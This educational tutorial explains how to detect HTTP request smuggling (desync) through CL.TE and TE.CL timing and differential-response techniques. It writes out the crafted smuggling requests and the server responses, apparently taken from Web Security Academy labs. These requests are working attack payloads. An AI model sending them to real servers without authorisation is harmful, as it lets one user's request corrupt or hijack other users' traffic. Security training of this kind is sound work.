<h1>How to Identify HTTP Desync Vulnerabilities - FOR EDUCATIONAL PURPOSES ONLY</h1>

Here we will learn how to Identify HTTP Desync using various tehchniques. If the front-end and back-end are vulnerable to HTTP Desync, we can potentially achieve HTTP Request Smuggling.

<h1>Timing Techniques</h1>

<h2>CL.TE Identification Via Timing Technique</h2>

If the front end prefers content-length and the backend prefers transfer-encoding: chunked, then the following request will cause a visible timing delay or server timeout.

[CL.TE Identification Timing Technique REQUEST]

```
POST / HTTP/1.1
Host: 0ab100b904c5e6c582587975007900ff.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

3
abc
X
```

[SERVER RESPONSE - TIMEOUT]

```
HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>
```

In the above request, the front-end (reverse-proxy) prefers the content-length and says 'okay, this request has 6 bytes...so the request ends at the "c"'...and then forwards the request to the back-end without the ending 'X'
character. The back-end (prefering transfer-encoding: chunked) receives the request and says 'okay, time to start reading chunks...the first chunk has 3 bytes...I see the bytes "abc\r\n" but that's only 5 bytes and there is no
0\r\n\r\n terminator or any bytes after that...so I'll wait until I get more data, or the 0\r\n\r\n to terminate the chunk'. The back-end waits for a terminator, or more bytes...and then the server times out. 
This identifies a CL.TE HTTP Desyncronization scenario

<h2>TE.CL Identification Via Timing Technique</h2>

If the front-end prefers transfer-encoding: chunked and the backend prefers content-length, then the following request will cause a visible timing delay or server timeout

[TE.CL Identification Timing Technique REQUEST]

```
POST / HTTP/1.1
Host: 0a47004703dce3878170ee02001900fb.web-security-academy.net
Transfer-Encoding: chunked
Content-Length: 6

0

X
```

[SERVER RESPONSE - TIMEOUT]

HTTP/1.1 500 Internal Server Error
Content-Type: text/html; charset=utf-8
Connection: close
Content-Length: 125

<html><head><title>Server Error: Proxy error</title></head><body><h1>Server Error: Communication timed out</h1></body></html>


Since the front-end server uses the Transfer-Encoding header, it will forward only part of this request, omitting the X. The back-end server uses the Content-Length header, expects more content in the message body,
and waits for the remaining content to arrive. This will cause an observable time delay.


<h1>Differential Responses</h1>

<h2>CL.TE Identification Via Differential Responses</h2>

1. Identify the baseline response for a request:

[Base Line Request]

```
POST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

q=smuggling
```

[RESPONSE]

```
HTTP/1.1 200 OK

...
```

2. Send the following request

[Poisioning the next request]

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 49
Transfer-Encoding: chunked

e
q=smuggling&x=
0

GET /404 HTTP/1.1
Foo: x
```

3. Resend the baseline request from step 1 and you should get a 404 error this time because the host header is poisioned with the smuggled request

[Resending the Baseline Request]

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

q=smuggling
```

[Response]

```
HTTP/1.1 404 Not Found
Content-Type: application/json; charset=utf-8
Set-Cookie: session=GFDZnU7bV673MsCGuU3gHZN2nh9VN1RI; Secure; HttpOnly; SameSite=None
X-Frame-Options: SAMEORIGIN
Connection: close
Content-Length: 11

"Not Found"
```

If the attack is successful, then the last two lines of this request are treated by the back-end server as belonging to the next request that is received. This will cause the subsequent "normal" request to look like this:

```
GET /404 HTTP/1.1
Foo: xPOST /search HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

q=smuggling
```

<h2>TE.CL Identification Via Differential Responses</h2>

To confirm a TE.CL HTTP Desync vulnerability via differential responses, follow these steps:

1. Identify a baseline response from the server to a request

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

2. Send the following request

```
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

7b
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0


```

3.  If the attack is successful, then everything from GET /404 onwards is treated by the back-end server as belonging to the next request that is received. This will cause the subsequent "normal" request to look like this:

```
GET /404 HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 144

x=
0

POST / HTTP/1.1
Host: vulnerable-website.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 14

query=smuggled
```

Since this request now contains an invalid URL, the server will respond with status code 404, indicating that the attack request did indeed interfere with it. 

